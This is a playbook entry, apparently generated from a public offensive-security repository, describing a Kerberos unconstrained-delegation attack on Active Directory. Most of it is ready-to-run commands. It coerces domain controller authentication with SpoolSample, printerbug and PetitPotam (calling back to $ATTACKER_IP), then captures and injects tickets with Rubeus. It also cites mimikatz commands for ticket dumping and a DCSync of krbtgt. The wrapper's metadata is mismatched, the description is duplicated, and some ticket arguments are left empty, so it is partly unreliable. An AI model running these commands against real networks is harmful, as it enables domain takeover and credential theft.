# Kerberos Delegation - Unconstrained Delegation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5A6105AC625A14F9`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/kerberos-delegation-unconstrained.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/kerberos-delegation-unconstrained.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

The goal is to gain DC Sync privileges using a computer account and the SpoolService bug. Requirements: Object with Property Trust this computer for delegation to any service (Kerberos only) Must have ADS_UF_TRUSTED_FOR_DELEGATION Must not have ADS_UF_NOT_DELEGATED flag User must not be in the Protected Users group User must not have the flag Account is sensitive and cannot be delegated

## Concept

The goal is to gain DC Sync privileges using a computer account and the SpoolService bug. Requirements: Object with Property Trust this computer for delegation to any service (Kerberos only) Must have ADS_UF_TRUSTED_FOR_DELEGATION Must not have ADS_UF_NOT_DELEGATED flag User must not be in the Protected Users group User must not have the flag Account is sensitive and cannot be delegated

## Objective

Reproduce the documented solution for Kerberos Delegation - Unconstrained Delegation and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- SpoolService status
- Monitor with Rubeus
- Force a connect back from the DC
- Load the ticket

## Tools

python, git, crackmapexec, bloodhound

## Phases

### analysis: SpoolService status

Check if the spool service is running on the remote host

```bash
ls \\dc01\pipe\spoolss
python rpcdump.py DOMAIN/user:password@{target_ip}
```

### analysis: Monitor with Rubeus

Monitor incoming connections from Rubeus.

```bash
Rubeus.exe monitor /interval:1
```

### exploitation: Force a connect back from the DC

Due to the unconstrained delegation, the TGT of the computer account (DC$) will be saved in the memory of the computer with unconstrained delegation. By default the domain controller computer account has DCSync rights over the domain object. SpoolSample is a PoC to coerce a Windows host to authenticate to an arbitrary server using a "feature" in the MS-RPRN RPC interface. If the attack worked you should get a TGT of the domain controller.

```bash
# From https://github.com/leechristensen/SpoolSample
.\SpoolSample.exe VICTIM-DC-NAME UNCONSTRAINED-SERVER-DC-NAME
.\SpoolSample.exe DC01.HACKER.LAB HELPDESK.HACKER.LAB
# DC01.HACKER.LAB is the domain controller we want to compromise
# HELPDESK.HACKER.LAB is the machine with delegation enabled that we control.

# From https://github.com/dirkjanm/krbrelayx
printerbug.py 'domain/username:password'@ 

# From https://gist.github.com/3xocyte/cfaf8a34f76569a8251bde65fe69dccc#gistcomment-2773689
python dementor.py -d domain -u username -p password
```

### analysis: Load the ticket

Extract the base64 TGT from Rubeus output and load it to our current session. Alternatively you could also grab the ticket using Mimikatz : mimikatz # sekurlsa::tickets Then you can use DCsync or another attack : mimikatz # lsadump::dcsync /user:HACKER\krbtgt

```bash
.\Rubeus.exe asktgs /ticket: /service:LDAP/dc.lab.local,cifs/dc.lab.local /ptt
```

**Expected:** output and load it to our current session.

### analysis: MS-EFSRPC Abuse with Unconstrained Delegation

Using PetitPotam, another tool to coerce a callback from the targeted machine, instead of SpoolSample.

```bash
# Coerce the callback
git clone https://github.com/topotam/PetitPotam
python3 petitpotam.py -d $DOMAIN -u $USER -p $PASSWORD $ATTACKER_IP $TARGET_IP
python3 petitpotam.py -d '' -u '' -p '' $ATTACKER_IP $TARGET_IP

# Extract the ticket
.\Rubeus.exe asktgs /ticket: /ptt
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/kerberos-delegation-unconstrained.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/kerberos-delegation-unconstrained.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
